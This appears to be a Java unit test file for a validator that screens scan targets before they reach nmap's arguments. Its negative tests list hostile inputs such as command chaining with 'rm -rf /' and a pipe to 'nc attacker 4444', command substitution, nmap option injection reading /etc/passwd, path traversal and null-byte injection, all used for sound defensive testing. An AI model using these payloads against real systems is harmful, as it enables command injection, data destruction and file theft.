package com.nabhishek.portscan.validation;

import com.nabhishek.portscan.domain.Target;
import com.nabhishek.portscan.domain.TargetType;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;
import org.junit.jupiter.params.provider.NullAndEmptySource;
import org.junit.jupiter.params.provider.ValueSource;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * Every string that reaches nmap's argv passed through TargetValidator. Each negative test is
 * named for the attack it represents; the payloads are the ones a reviewer would try first.
 */
class TargetValidatorTest {

    private final TargetValidator validator = new TargetValidator();

    // ---- attacks ------------------------------------------------------------------------------

    @ParameterizedTest
    @ValueSource(strings = {"example.com; rm -rf /", "example.com && whoami", "example.com | nc attacker 4444",
            "example.com;id", "example.com&&id", "example.com||id"})
    void rejectsShellCommandChaining(String payload) {
        assertRejected(payload);
    }

    @ParameterizedTest
    @ValueSource(strings = {"$(whoami).example.com", "`id`.example.com", "${IFS}example.com"})
    void rejectsShellCommandSubstitution(String payload) {
        assertRejected(payload);
    }

    @ParameterizedTest
    @ValueSource(strings = {"example.com\nmalicious", "example.com\r\nmalicious", "example.com\nX-Injected: 1"})
    void rejectsNewlineInjection(String payload) {
        assertRejected(payload);
    }

    @ParameterizedTest
    @ValueSource(strings = {"example.com\u0000", "example.com\u0000.evil.com", "\u0000example.com"})
    void rejectsNullByteInjection(String payload) {
        assertRejected(payload);
    }

    /** Even without a shell, a target starting with '-' would be parsed by nmap as an option. */
    @ParameterizedTest
    @ValueSource(strings = {"-oN /etc/passwd", "--script=http-shellshock", "-iL/etc/passwd", "-sV", "--resume"})
    void rejectsNmapOptionInjection(String payload) {
        assertRejected(payload);
    }

    @ParameterizedTest
    @ValueSource(strings = {"../../etc/passwd", "/etc/passwd", "..\\..\\windows"})
    void rejectsPathTraversal(String payload) {
        assertRejected(payload);
    }

    @ParameterizedTest
    @ValueSource(strings = {"exa mple.com", "example.com\tmalicious", "example .com"})
    void rejectsEmbeddedWhitespace(String payload) {
        assertRejected(payload);
    }

    @ParameterizedTest
    @NullAndEmptySource
    @ValueSource(strings = {"   ", "\t\n"})
    void rejectsBlankInput(String payload) {
        assertRejected(payload);
    }

    @Test
    void rejectsHostnameLongerThan253Characters() {
        assertRejected(hostnameOfLength(254));
    }

    @ParameterizedTest
    @ValueSource(strings = {"999.999.999.999", "256.1.1.1", "1.2.3", "1.2.3.4.5", "01.2.3.4", "127.1"})
    void rejectsMalformedIpv4(String payload) {
        assertRejected(payload);
    }

    @ParameterizedTest
    @ValueSource(strings = {"2001:db8::zz", "1:2", ":::", "fe80::1%eth0", "::ffff:1.2.3.4"})
    void rejectsMalformedOrScopedIpv6(String payload) {
        assertRejected(payload);
    }

    @ParameterizedTest
    @ValueSource(strings = {"example..com", ".example.com", "-example.com", "example-.com", "exa_mple.com",
            "example.com..", "."})
    void rejectsMalformedHostnames(String payload) {
        assertRejected(payload);
    }

    @Test
    void rejectsLabelLongerThan63Characters() {
        assertRejected("a".repeat(64) + ".com");
    }

    /** Targets are hosts, not URLs: schemes, ports, credentials and paths are all rejected. */
    @ParameterizedTest
    @ValueSource(strings = {"http://example.com", "example.com:80", "user@example.com", "example.com/path",
            "[::1]"})
    void rejectsUrlSyntax(String payload) {
        assertRejected(payload);
    }

    /** "exаmple.com" with a Cyrillic 'а': an allowlist of ASCII rejects homographs for free. */
    @Test
    void rejectsUnicodeHomograph() {
        assertRejected("exаmple.com");
    }

    // ---- valid targets ------------------------------------------------------------------------

    @ParameterizedTest
    @CsvSource({
            "127.0.0.1,          IPV4",
            "10.0.0.255,         IPV4",
            "::1,                IPV6",
            "2001:db8::1,        IPV6",
            "localhost,          HOSTNAME",
            "scanme.nmap.org,    HOSTNAME",
            "a-b.example.co.uk,  HOSTNAME",
            "example.com.,       HOSTNAME",
            "xn--bcher-kva.example, HOSTNAME"
    })
    void acceptsValidTargets(String raw, TargetType expectedType) {
        assertThat(validator.validate(raw)).isEqualTo(new Target(raw, expectedType));
    }

    @Test
    void acceptsHostnameOfExactly253Characters() {
        String hostname = hostnameOfLength(253);
        assertThat(validator.validate(hostname).type()).isEqualTo(TargetType.HOSTNAME);
    }

    @Test
    void stripsSurroundingWhitespaceAndLowerCases() {
        assertThat(validator.validate("  ScanMe.Nmap.ORG \n")).isEqualTo(new Target("scanme.nmap.org", TargetType.HOSTNAME));
    }

    @Test
    void lowerCasesIpv6HexDigits() {
        assertThat(validator.validate("2001:DB8::A").value()).isEqualTo("2001:db8::a");
    }

    @Test
    void rejectionCarriesTheRawInputSeparatelyFromTheMessage() {
        assertThatThrownBy(() -> validator.validate("exa mple.com"))
                .isInstanceOfSatisfying(InvalidTargetException.class, e -> {
                    assertThat(e.rawInput()).isEqualTo("exa mple.com");
                    assertThat(e.getMessage()).doesNotContain("exa mple.com");
                });
    }

    // ---- helpers ------------------------------------------------------------------------------

    private void assertRejected(String payload) {
        assertThatThrownBy(() -> validator.validate(payload)).isInstanceOf(InvalidTargetException.class);
    }

    /** A syntactically valid hostname (labels of 'a', max 63 chars each) of exactly {@code length}. */
    private static String hostnameOfLength(int length) {
        StringBuilder sb = new StringBuilder();
        while (sb.length() < length) {
            if (!sb.isEmpty()) {
                sb.append('.');
            }
            sb.append("a".repeat(Math.min(63, length - sb.length())));
        }
        return sb.toString();
    }
}
